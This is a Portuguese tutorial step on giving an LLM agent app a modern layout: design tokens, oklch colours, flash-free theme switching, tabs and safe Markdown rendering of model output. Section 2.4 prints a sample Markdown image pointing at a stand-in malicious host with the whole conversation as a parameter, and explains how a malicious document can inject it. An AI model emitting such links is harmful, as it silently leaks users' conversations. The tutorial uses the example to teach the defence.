# Fase 1 · Etapa 09 — Layout moderno

## 1. Objetivo

Dar identidade visual ao sistema: menu lateral, abas no agente, tema claro e escuro e chat com texto
formatado.

**O que você vai aprender:** como mudar o visual inteiro por um arquivo, trocar de tema sem piscar e
mostrar o texto de um modelo com segurança.

---

## 2. Conceitos

### 2.1 Tokens de design

Um componente não diz "roxo". Ele diz `bg-primary`, e um único arquivo define o que é `primary` em cada
tema:

```css
:root { --primary: oklch(0.48 0.17 283); }
.dark { --primary: oklch(0.76 0.11 288); }
```
Foi assim que todas as telas mudaram de cor sem editar uma por uma.

### 2.2 Por que `oklch`

O primeiro número é a **claridade percebida**. Duas cores com o mesmo valor parecem igualmente claras,
o que não acontece em `hsl`. Fica mais fácil criar pares legíveis.

### 2.3 O clarão do tema errado

O servidor não sabe qual tema você usa. Se o React trocar o tema depois de carregar, quem usa o escuro vê
um clarão branco. A solução é um script pequeno no `<head>`, que roda **antes** da primeira pintura.

### 2.4 Texto de modelo não é confiável

Markdown parece inofensivo, mas uma imagem faz o navegador acessar um endereço **sozinho**:

```
![x](https://site-malicioso.com/?dados=CONVERSA_INTEIRA)
```
Se um documento malicioso convencer o modelo a escrever isso, a conversa vaza sem nenhum clique. É um
ataque real contra apps de LLM.

---

## 3. Passo a passo

### 3.1 Escolher antes de construir

Três esboços foram comparados antes de mexer nas telas. O escolhido foi o A, com abas, porque
"Conhecimento" (Fase 2) e "Ferramentas" (Fase 3) vão precisar de uma tela inteira cada.

### 3.2 `src/lib/theme.ts`

O sistema segue o tema do computador até você escolher o outro. Escolher de volta o tema do computador
**apaga** a escolha, e ele volta a acompanhar.

`suppressHydrationWarning` no `<html>` avisa o React que a classe vai diferir de propósito.

### 3.3 O menu

É um só componente, que fica ao lado em telas grandes e no topo nas pequenas. `aria-current="page"`
diz ao leitor de tela onde a pessoa está.

### 3.4 As abas do agente

O formulário e o chat ficam **escondidos**, não removidos, ao trocar de aba. Removidos, perderiam o texto
digitado e a conversa. Em telas pequenas aparece a aba **Testar**; nas grandes o chat fica sempre ao lado.

O botão de salvar acompanha a rolagem, porque o formulário é longo.

### 3.5 `chat/markdown.tsx`

| Risco | Tratamento |
|---|---|
| HTML no texto | a biblioteca não executa |
| Link `javascript:` | a biblioteca remove |
| Imagem | vira o texto "[imagem: …]" |
| Link enganoso | o endereço aparece ao passar o mouse |

Só o texto do **agente** é formatado. O que a pessoa escreveu aparece como ela escreveu.

---

## 4. Como testar

```bash
make check-frontend
```
Esperado: **84 testes passando** no fim desta etapa.

Na tela, com `make up`: troque o tema no botão do menu, recarregue e veja que não pisca. Peça ao agente
uma lista com negrito.

Medimos o contraste entre texto e fundo dos principais pares de cores nos dois temas. O mínimo
recomendado para texto comum é 4,5.

---

## 5. Erros comuns / armadilhas

- **Cor fixa no componente.** Fica ilegível no outro tema.
- **Aplicar o tema em um `useEffect`.** Roda tarde, e a tela pisca.
- **Permitir imagens no Markdown do modelo.** Abre um caminho para vazar dados.
- **Títulos do Markdown como `<h1>`.** Bagunçam a estrutura da página para leitores de tela.
- **Julgar cores por um print durante a troca de tema.** A transição pode estar no meio.

---

## 6. Perguntas de entrevista

**1. O que são tokens de design?**
Nomes com significado, como `primary` e `muted`, no lugar de valores. O componente usa o nome, e o tema
define o valor.

**2. Como evitar o clarão ao carregar no tema escuro?**
Com um script no `<head>`, que lê a preferência e aplica a classe antes da primeira pintura.

**3. Que riscos existem ao renderizar Markdown gerado por um LLM?**
HTML e links perigosos (XSS) e vazamento de dados por imagens, que o navegador busca sozinho.

**4. Como garantir acessibilidade em dois temas?**
Medindo o contraste nos dois, não usando só cor para passar informação e testando com teclado.

---

## 7. Para ir além

- Mude o tom (o terceiro número) de `--primary` em `globals.css` e veja o sistema inteiro mudar.
- Pesquise *Content Security Policy*, uma segunda barreira contra imagens e scripts externos.
- Leia sobre *markdown image exfiltration* em produtos com LLM.
